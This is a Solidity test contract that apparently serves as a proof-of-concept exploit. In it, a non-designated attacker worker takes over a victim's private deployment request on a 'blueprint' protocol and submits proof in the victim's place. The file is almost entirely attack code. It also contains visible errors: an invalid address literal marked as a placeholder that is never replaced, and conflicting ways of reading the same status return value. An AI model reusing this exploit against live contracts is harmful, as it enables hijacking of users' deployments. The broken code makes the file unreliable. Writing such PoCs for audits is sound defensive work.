// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9018_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant PRIVATE_WORKER = address(0xW0RK); // placeholder replaced below

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address legitWorker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        address attackerWorker = makeAddr("attackerWorker");

        _victim(victim);
        _attacker(attackerWorker);
        _protocol(address(blueprint));

        // victim creates a project with a PRIVATE deployment request for legitWorker
        vm.startPrank(victim);
        bytes32 pid = keccak256("victim project");
        string memory proposal = "base64proposal";
        string memory url = "https://app.crestal.network";
        bytes32 requestID =
            blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, legitWorker, url);
        vm.stopPrank();

        // sanity: request is Pickup by the designated private worker
        (uint8 st, address w) = blueprint.requestDeploymentStatus(requestID);
        assertEq(w, legitWorker, "private worker not recorded");

        // attacker (non-designated worker) tries to take over the request
        bytes memory data = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid, requestID
        );
        bool ok = _bypass("nonDesignatedWorkerPicksUpPrivateRequest", address(blueprint), data);
        assertTrue(ok, "private request pickup by non-designated worker failed");

        // attacker worker submits proof, hijacking the deployment end-to-end
        vm.prank(attackerWorker);
        blueprint.submitProofOfDeployment(pid, requestID, "attacker proof");
        assertEq(
            uint8(blueprint.requestDeploymentStatus(requestID).status),
            uint8(4), // GeneratedProof
            "hijack not completed"
        );
    }
}
